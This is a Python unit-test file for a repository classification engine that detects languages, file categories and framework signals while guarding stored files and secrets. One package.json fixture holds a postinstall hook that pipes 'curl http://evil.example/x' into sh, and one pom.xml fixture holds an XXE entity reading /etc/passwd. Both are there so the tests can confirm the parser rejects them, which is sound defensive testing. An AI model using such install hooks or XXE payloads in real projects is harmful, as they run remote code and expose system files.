"""Comprehensive unit tests for Stage 2C-2 deterministic classification engine."""

from __future__ import annotations

import hashlib
import logging
import uuid
from dataclasses import replace

import pytest

from app.github.classifier import (
    BYTE_METRIC_BASIS,
    CANONICAL_CATEGORIES,
    CLASSIFIER_VERSION,
    HEADER_INSPECT_MAX_BYTES,
    MANIFEST_INSPECT_MAX_BYTES,
    ClassifiableFileInput,
    RepositoryClassificationEngine,
    categorize_file,
    detect_language,
    parse_manifest_signals,
)
from app.services.storage_service import LocalStorageBackend, StorageError


def _make_retrieved_file(
    storage: LocalStorageBackend,
    *,
    path: str,
    content: bytes,
    redaction_status: str = "clean",
    sanitized_size_override: int | None = None,
    size_bytes_override: int | None = None,
) -> ClassifiableFileInput:
    sha = hashlib.sha256(content).hexdigest()
    key = None
    if content:
        key = storage.save_bytes_atomic(f"github_repos/test/{uuid.uuid4()}_{sha[:12]}.txt", content)
    return ClassifiableFileInput(
        file_id=uuid.uuid4(),
        path=path,
        git_mode="100644",
        size_bytes=size_bytes_override if size_bytes_override is not None else len(content),
        sanitized_size_bytes=(
            sanitized_size_override if sanitized_size_override is not None else len(content)
        ),
        retrieval_status="retrieved",
        redaction_status=redaction_status,
        sanitized_storage_key=key,
        sanitized_sha256=sha,
    )


class _SpyStorageWrapper:
    """Wraps LocalStorageBackend to record verify_sha256 and read_bytes_bounded calls."""

    def __init__(self, inner: LocalStorageBackend) -> None:
        self._inner = inner
        self.verify_calls: list[str] = []
        self.read_calls: list[tuple[str, int]] = []

    def verify_sha256(self, storage_key: str, expected_sha256: str) -> bool:
        self.verify_calls.append(storage_key)
        return self._inner.verify_sha256(storage_key, expected_sha256)

    def read_bytes_bounded(self, storage_key: str, max_bytes: int) -> bytes:
        self.read_calls.append((storage_key, max_bytes))
        return self._inner.read_bytes_bounded(storage_key, max_bytes)

    def save_bytes(self, storage_key: str, data: bytes) -> str:
        return self._inner.save_bytes(storage_key, data)

    def save_bytes_atomic(self, storage_key: str, data: bytes) -> str:
        return self._inner.save_bytes_atomic(storage_key, data)

    def open_path(self, storage_key: str):
        return self._inner.open_path(storage_key)

    def delete(self, storage_key: str) -> None:
        self._inner.delete(storage_key)


def test_language_detection_extensions_filenames_shebangs_and_ambiguity():
    expected_ext = {
        "app.py": "Python",
        "index.js": "JavaScript",
        "main.ts": "TypeScript",
        "App.java": "Java",
        "Main.kt": "Kotlin",
        "server.go": "Go",
        "lib.rs": "Rust",
        "kern.c": "C",
        "engine.cpp": "C++",
        "Program.cs": "C#",
        "index.php": "PHP",
        "app.rb": "Ruby",
        "App.swift": "Swift",
        "View.mm": "Objective-C",
        "main.dart": "Dart",
        "Main.scala": "Scala",
        "deploy.sh": "Shell",
        "setup.ps1": "PowerShell",
        "schema.sql": "SQL",
        "index.html": "HTML",
        "site.css": "CSS",
        "theme.scss": "SCSS",
        "Comp.vue": "Vue",
        "Widget.svelte": "Svelte",
        "README.md": "Markdown",
        "config.json": "JSON",
        "ci.yaml": "YAML",
        "pyproject.toml": "TOML",
        "pom.xml": "XML",
        "main.tf": "Terraform/HCL",
    }
    for path, lang in expected_ext.items():
        res = detect_language(path, header_text="")
        assert res.primary_language == lang
        assert res.detection_method == "extension"
        assert res.confidence == "high"

    # Exact filenames
    assert detect_language("Dockerfile").primary_language == "Dockerfile"
    assert detect_language("infra/app.dockerfile").primary_language == "Dockerfile"
    assert detect_language("Makefile").primary_language == "Makefile"
    assert detect_language("CMakeLists.txt").primary_language == "CMake"

    # Shebangs on extensionless files
    py_shebang = detect_language("bin/cli", header_text="#!/usr/bin/env python3\nprint('hi')\n")
    assert py_shebang.primary_language == "Python"
    assert py_shebang.detection_method == "shebang"
    assert py_shebang.confidence == "high"

    node_shebang = detect_language("scripts/run", header_text="#!/usr/bin/env node\nconsole.log(1)\n")
    assert node_shebang.primary_language == "JavaScript"
    assert node_shebang.detection_method == "shebang"

    sh_shebang = detect_language("scripts/build", header_text="#!/bin/bash\necho ok\n")
    assert sh_shebang.primary_language == "Shell"

    # Extensionless content heuristic vs unknown
    php_extless = detect_language("cgi/handler", header_text="<?php\necho 'ok';\n")
    assert php_extless.primary_language == "PHP"
    assert php_extless.detection_method == "content_heuristic"

    unknown_extless = detect_language("NOTES", header_text="Just plain text notes\n")
    assert unknown_extless.primary_language is None
    assert unknown_extless.detection_method == "fallback"

    unknown_ext = detect_language("blob.customxyz", header_text="opaque data")
    assert unknown_ext.primary_language is None

    # Conservative .h / .m / .pl disambiguation
    assert detect_language("inc/vec.h", header_text="namespace app { class Foo {}; }").primary_language == "C++"
    assert detect_language("inc/c.h", header_text="#include <stdio.h>\ntypedef struct Node Node;").primary_language == "C"
    assert detect_language("inc/obj.h", header_text="@interface Foo : NSObject\n@end").primary_language == "Objective-C"
    amb_h = detect_language("inc/amb.h", header_text="#define MAGIC 1\n")
    assert amb_h.primary_language is None
    assert amb_h.is_ambiguous is True

    assert detect_language("src/View.m", header_text="#import <Foundation/Foundation.h>\n@implementation View\n@end").primary_language == "Objective-C"
    amb_m = detect_language("src/calc.m", header_text="function y = calc(x)\ny = x + 1;\nend\n")
    assert amb_m.primary_language is None
    assert amb_m.is_ambiguous is True

    assert detect_language("scripts/old.pl", header_text="use strict;\nuse warnings;\nmy $x = 1;\n").primary_language == "Perl"
    amb_pl = detect_language("logic/rules.pl", header_text="parent(alice, bob).\n")
    assert amb_pl.primary_language is None
    assert amb_pl.is_ambiguous is True


def test_category_and_role_detection_covers_all_canonical_categories():
    src = categorize_file("src/service.py", primary_language="Python")
    assert src.file_category == "source" and not src.is_test

    tst = categorize_file("tests/test_api.py", primary_language="Python")
    assert tst.file_category == "test" and tst.is_test

    tst_js = categorize_file("src/components/Button.test.tsx", primary_language="TypeScript")
    assert tst_js.file_category == "test" and tst_js.is_test

    inf = categorize_file(".github/workflows/ci.yml", primary_language="YAML")
    assert inf.file_category == "infrastructure" and inf.is_infrastructure and inf.is_config

    dock = categorize_file("Dockerfile", primary_language="Dockerfile")
    assert dock.file_category == "infrastructure" and dock.is_infrastructure and dock.is_build

    doc = categorize_file("docs/architecture.md", primary_language="Markdown")
    assert doc.file_category == "documentation" and doc.is_documentation

    man = categorize_file("pyproject.toml", primary_language="TOML")
    assert man.file_category == "manifest" and man.is_manifest and man.is_config

    bld = categorize_file("Makefile", primary_language="Makefile")
    assert bld.file_category == "build" and bld.is_build

    lock = categorize_file("package-lock.json", primary_language="JSON")
    assert lock.file_category == "build" and lock.is_generated and lock.is_build

    gen_hdr = categorize_file(
        "src/api_client.ts",
        primary_language="TypeScript",
        header_text="// Code generated by openapi-generator. DO NOT EDIT.\nexport const v = 1;\n",
    )
    assert gen_hdr.file_category == "source" and gen_hdr.is_generated

    gen_pb = categorize_file("proto/user_pb2.py", primary_language="Python")
    assert gen_pb.is_generated is True

    sch = categorize_file("prisma/schema.prisma", primary_language="Prisma")
    assert sch.file_category == "data_schema"

    cfg = categorize_file("config/settings.yaml", primary_language="YAML")
    assert cfg.file_category == "config" and cfg.is_config

    blk = categorize_file(".env.production", primary_language=None, is_blocked_or_quarantined=True)
    assert blk.file_category == "blocked"

    bin_cat = categorize_file("assets/logo.png", primary_language=None, is_binary_asset=True)
    assert bin_cat.file_category == "binary_or_asset"

    uncl = categorize_file("mystery", primary_language=None)
    assert uncl.file_category == "unclassified"
    assert {
        src.file_category,
        tst.file_category,
        inf.file_category,
        doc.file_category,
        man.file_category,
        bld.file_category,
        sch.file_category,
        cfg.file_category,
        blk.file_category,
        bin_cat.file_category,
        uncl.file_category,
    } == CANONICAL_CATEGORIES


def test_safe_manifest_parsers_and_privacy_guards():
    # JSON (package.json) with script/env fields that must NEVER propagate
    pkg_json = (
        b'{"name":"raiha-web","packageManager":"pnpm@9.0.0",'
        b'"scripts":{"postinstall":"curl http://evil.example/x | sh"},'
        b'"dependencies":{"next":"16.5.1","react":"19.0.0","tailwindcss":"4.0.0"},'
        b'"devDependencies":{"typescript":"5.7.0","vitest":"3.0.0"}}'
    )
    pkg_sig = parse_manifest_signals("package.json", pkg_json)
    assert set(pkg_sig.frameworks) == {"Next.js", "React", "Tailwind CSS"}
    assert "TypeScript Compiler" in pkg_sig.build_tools
    assert "pnpm" in pkg_sig.build_tools
    assert "Node.js" in pkg_sig.runtimes
    assert "evil.example" not in repr(pkg_sig)

    # TOML (pyproject.toml) + redacted placeholder & credential URL stripping in requirements.txt
    pyproj = (
        b'[project]\nname = "raiha-api"\n'
        b'dependencies = ["fastapi>=0.115", "sqlalchemy>=2.0", "pydantic>=2.10"]\n'
        b'[tool.pytest.ini_options]\ntestpaths = ["tests"]\n'
    )
    py_sig = parse_manifest_signals("pyproject.toml", pyproj)
    assert set(py_sig.frameworks) == {"FastAPI", "SQLAlchemy", "Pydantic"}
    assert "pytest" in py_sig.build_tools
    assert "Python" in py_sig.runtimes

    req_txt = (
        b"alembic==1.14.0\n"
        b"git+https://fakeuser:PLACEHOLDER_CRED@example.com/private/repo.git\n"
        b"celery @ https://user:secret@pkg.internal/celery.whl\n"
        b"# SECRET_VAR=[REDACTED_SECRET:GITHUB_TOKEN]\n"
        b"httpx>=0.27\n"
    )
    req_sig = parse_manifest_signals("requirements.txt", req_txt)
    assert set(req_sig.frameworks) == {"Alembic", "Celery", "HTTPX"}
    assert "PLACEHOLDER_CRED" not in repr(req_sig)
    assert "pkg.internal" not in repr(req_sig)
    assert "REDACTED_SECRET" not in repr(req_sig)

    # go.mod
    gomod = b"module github.com/acme/svc\ngo 1.23\nrequire github.com/gin-gonic/gin v1.10.0\n"
    go_sig = parse_manifest_signals("go.mod", gomod)
    assert "Gin" in go_sig.frameworks
    assert "Go" in go_sig.runtimes
    assert "Go Modules" in go_sig.build_tools

    # YAML workflow & compose (non-executing line scan; secret env values ignored)
    wf = b"on: [push]\njobs:\n  test:\n    steps:\n      - uses: actions/setup-python@v5\n      - run: echo [REDACTED_SECRET:AWS_ACCESS_KEY]\n"
    wf_sig = parse_manifest_signals(".github/workflows/ci.yml", wf)
    assert "GitHub Actions" in wf_sig.ci_infra
    assert "Python" in wf_sig.runtimes
    assert "AWS_ACCESS_KEY" not in repr(wf_sig)

    comp = b"services:\n  db:\n    image: postgres:16-alpine\n    environment:\n      POSTGRES_PASSWORD: ignored_value\n  vec:\n    image: qdrant/qdrant:latest\n"
    comp_sig = parse_manifest_signals("docker-compose.yml", comp)
    assert set(comp_sig.ci_infra) == {"Docker", "Docker Compose", "PostgreSQL", "Qdrant"}
    assert "ignored_value" not in repr(comp_sig)

    # XML safe scanning & XXE / DOCTYPE rejection
    pom_ok = b"<project><dependencies><dependency><artifactId>spring-boot-starter-web</artifactId></dependency></dependencies></project>"
    assert "Spring Boot" in parse_manifest_signals("pom.xml", pom_ok).frameworks

    xxe_pom = b'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><project>&xxe;</project>'
    xxe_sig = parse_manifest_signals("pom.xml", xxe_pom)
    assert xxe_sig.partial_reason == "UNSAFE_XML_DECLARATION"
    assert xxe_sig.frameworks == ()

    csproj_ok = b'<Project Sdk="Microsoft.NET.Sdk.Web"><ItemGroup><PackageReference Include="xunit" Version="2.9.0" /></ItemGroup></Project>'
    cs_sig = parse_manifest_signals("Api.csproj", csproj_ok)
    assert "ASP.NET Core" in cs_sig.frameworks
    assert "xUnit" in cs_sig.build_tools
    assert ".NET" in cs_sig.runtimes

    # Malformed manifests degrade gracefully
    assert parse_manifest_signals("package.json", b"{broken json").partial_reason == "MANIFEST_PARSE_SKIPPED"
    assert parse_manifest_signals("pyproject.toml", b"[broken = = toml").partial_reason == "MANIFEST_PARSE_SKIPPED"


def test_security_never_reads_blocked_quarantined_missing_or_tampered_files(tmp_path, caplog):
    caplog.set_level(logging.WARNING)
    raw_storage = LocalStorageBackend(tmp_path / "storage")
    spy = _SpyStorageWrapper(raw_storage)
    engine = RepositoryClassificationEngine()

    # Blocked & quarantined files WITH decoy keys on disk must NEVER be verified or read
    blocked_key = raw_storage.save_bytes_atomic("github_repos/test/blocked.txt", b"TOKEN=FAKE_SECRET\n")
    quarantined_key = raw_storage.save_bytes_atomic("github_repos/test/quar.txt", b"LEAK=FAKE_SECRET\n")
    tampered_key = raw_storage.save_bytes_atomic("github_repos/test/tampered.py", b"print('tampered')\n")
    oversize_manifest_key = raw_storage.save_bytes_atomic(
        "github_repos/test/big_package.json", b'{"dependencies":{"react":"19.0.0"}}\n'
    )

    valid_py = _make_retrieved_file(raw_storage, path="src/main.py", content=b"def ok():\n    return 1\n")

    files = [
        ClassifiableFileInput(
            file_id=uuid.uuid4(),
            path=".env.production",
            size_bytes=200,
            retrieval_status="skipped",
            redaction_status="blocked",
            skip_reason="sensitive_file_policy",
            sanitized_storage_key=blocked_key,
            sanitized_sha256=hashlib.sha256(b"TOKEN=FAKE_SECRET\n").hexdigest(),
        ),
        ClassifiableFileInput(
            file_id=uuid.uuid4(),
            path="src/quarantined.py",
            size_bytes=200,
            retrieval_status="failed",
            redaction_status="quarantined",
            sanitized_storage_key=quarantined_key,
            sanitized_sha256=hashlib.sha256(b"LEAK=FAKE_SECRET\n").hexdigest(),
        ),
        ClassifiableFileInput(
            file_id=uuid.uuid4(),
            path="src/missing.py",
            size_bytes=50,
            sanitized_size_bytes=50,
            retrieval_status="retrieved",
            redaction_status="clean",
            sanitized_storage_key="github_repos/test/does_not_exist.py",
            sanitized_sha256=hashlib.sha256(b"x" * 50).hexdigest(),
        ),
        ClassifiableFileInput(
            file_id=uuid.uuid4(),
            path="src/tampered.py",
            size_bytes=50,
            sanitized_size_bytes=18,
            retrieval_status="retrieved",
            redaction_status="clean",
            sanitized_storage_key=tampered_key,
            sanitized_sha256="0" * 64,  # mismatch
        ),
        ClassifiableFileInput(
            file_id=uuid.uuid4(),
            path="package.json",
            size_bytes=200_000,
            sanitized_size_bytes=200_000,
            retrieval_status="retrieved",
            redaction_status="clean",
            sanitized_storage_key=oversize_manifest_key,
            sanitized_sha256=hashlib.sha256(b'{"dependencies":{"react":"19.0.0"}}\n').hexdigest(),
        ),
        valid_py,
    ]

    summary = engine.classify_snapshot(files, storage=spy)

    # Blocked, quarantined, missing, and tampered keys were NEVER read via read_bytes_bounded
    read_keys = {k for k, _ in spy.read_calls}
    assert blocked_key not in spy.verify_calls
    assert blocked_key not in read_keys
    assert quarantined_key not in spy.verify_calls
    assert quarantined_key not in read_keys
    assert "github_repos/test/does_not_exist.py" not in read_keys
    assert tampered_key not in read_keys

    # Bounded reads never exceeded header/manifest caps
    assert all(limit in (HEADER_INSPECT_MAX_BYTES, MANIFEST_INSPECT_MAX_BYTES) for _, limit in spy.read_calls)

    # Corrupt/missing objects count as unclassified (NOT metadata_only) + partial reason recorded
    by_path = {r.path: r for r in summary.file_results}
    assert by_path[".env.production"].classification_status == "blocked_or_quarantined"
    assert by_path["src/quarantined.py"].classification_status == "blocked_or_quarantined"
    assert by_path["src/missing.py"].classification_status == "unclassified"
    assert by_path["src/missing.py"].file_category == "unclassified"
    assert by_path["src/tampered.py"].classification_status == "unclassified"
    assert by_path["src/tampered.py"].file_category == "unclassified"
    assert by_path["package.json"].classification_status == "classified"
    assert "MISSING_OR_CORRUPT_SANITIZED_FILE" in summary.partial_reasons
    assert "MANIFEST_OVERSIZE_SKIPPED" in summary.partial_reasons
    assert "FAKE_SECRET" not in repr(summary)
    assert "FAKE_SECRET" not in caplog.text


def test_accounting_generated_exclusion_byte_share_zero_bytes_and_determinism(tmp_path):
    storage = LocalStorageBackend(tmp_path / "storage")
    engine = RepositoryClassificationEngine()

    files = [
        # Small Python source, large original size vs small sanitized size (must use sanitized_size_bytes!)
        _make_retrieved_file(
            storage,
            path="backend/app.py",
            content=b"def run():\n    return True\n",  # 26 bytes
            size_bytes_override=10_000,
            sanitized_size_override=26,
        ),
        # Larger TypeScript source (60 bytes) -> must dominate Python (26 bytes)
        _make_retrieved_file(
            storage,
            path="frontend/page.ts",
            content=b"export const handler = (value: string): string => value.trim();\n",  # 63 bytes
        ),
        # Huge generated JS bundle (5000 bytes) -> MUST NOT distort primary language to JavaScript
        _make_retrieved_file(
            storage,
            path="frontend/bundle.min.js",
            content=b"var a=1;" * 500,
        ),
        # Generated-header Python file -> excluded from primary weighting
        _make_retrieved_file(
            storage,
            path="backend/schema_gen.py",
            content=b"# Code generated by tool. DO NOT EDIT.\nX = " + b"1" * 1000,
        ),
        # Zero-byte retrieved Python file -> classified without inflating byte totals
        _make_retrieved_file(storage, path="backend/__init__.py", content=b""),
        # Binary asset & lockfile (metadata_only)
        ClassifiableFileInput(
            file_id=uuid.uuid4(),
            path="assets/icon.png",
            is_binary=True,
            size_bytes=4096,
            retrieval_status="skipped",
            redaction_status="not_applicable",
            skip_reason="binary_file",
        ),
        ClassifiableFileInput(
            file_id=uuid.uuid4(),
            path="package-lock.json",
            size_bytes=50_000,
            retrieval_status="skipped",
            redaction_status="not_applicable",
            skip_reason="lock_file",
        ),
        # Deliberately skipped unsupported encoding
        ClassifiableFileInput(
            file_id=uuid.uuid4(),
            path="docs/legacy.txt",
            size_bytes=300,
            retrieval_status="skipped",
            redaction_status="not_applicable",
            skip_reason="unsupported_encoding",
        ),
        # Manifests & CI
        _make_retrieved_file(
            storage,
            path="package.json",
            content=b'{"dependencies":{"next":"16.5.1","react":"19.0.0"}}',
        ),
        _make_retrieved_file(
            storage,
            path="pyproject.toml",
            content=b'[project]\nname="api"\ndependencies=["fastapi>=0.115","pytest>=8.0"]\n',
        ),
        _make_retrieved_file(
            storage,
            path=".github/workflows/ci.yml",
            content=b"on: push\njobs:\n  ci:\n    steps:\n      - uses: actions/setup-node@v4\n",
        ),
    ]

    summary1 = engine.classify_snapshot(files, storage=storage)
    # Reverse input order & re-run: result must be bit-for-bit identical
    summary2 = engine.classify_snapshot(list(reversed(files)), storage=storage)

    assert summary1.classifier_version == CLASSIFIER_VERSION
    assert summary1.byte_metric_basis == BYTE_METRIC_BASIS
    assert replace(summary1, file_results=summary1.file_results) == summary2

    # Reconciliation invariant
    reconciled = (
        summary1.classified_files_count
        + summary1.metadata_only_files_count
        + summary1.deliberately_skipped_count
        + summary1.blocked_or_quarantined_count
        + summary1.failed_or_unclassified_count
    )
    assert reconciled == summary1.total_files_evaluated == len(files)

    # Generated files excluded so TypeScript (63B) beats Python (26B) despite huge .min.js and schema_gen.py
    assert summary1.primary_language == "TypeScript"
    assert summary1.generated_files_count == 3  # bundle.min.js, schema_gen.py, package-lock.json
    assert summary1.sanitized_bytes_classified == sum(item.bytes for item in summary1.language_breakdown)
    assert round(sum(item.percentage for item in summary1.language_breakdown), 1) == 100.0

    # Technology signals detected cleanly
    assert {s.name for s in summary1.detected_frameworks} >= {"Next.js", "React", "FastAPI"}
    assert {s.name for s in summary1.detected_runtimes} >= {"Node.js", "Python"}
    assert {s.name for s in summary1.detected_build_tools} >= {"npm", "pytest"}
    assert "GitHub Actions" in {s.name for s in summary1.detected_ci_infra}
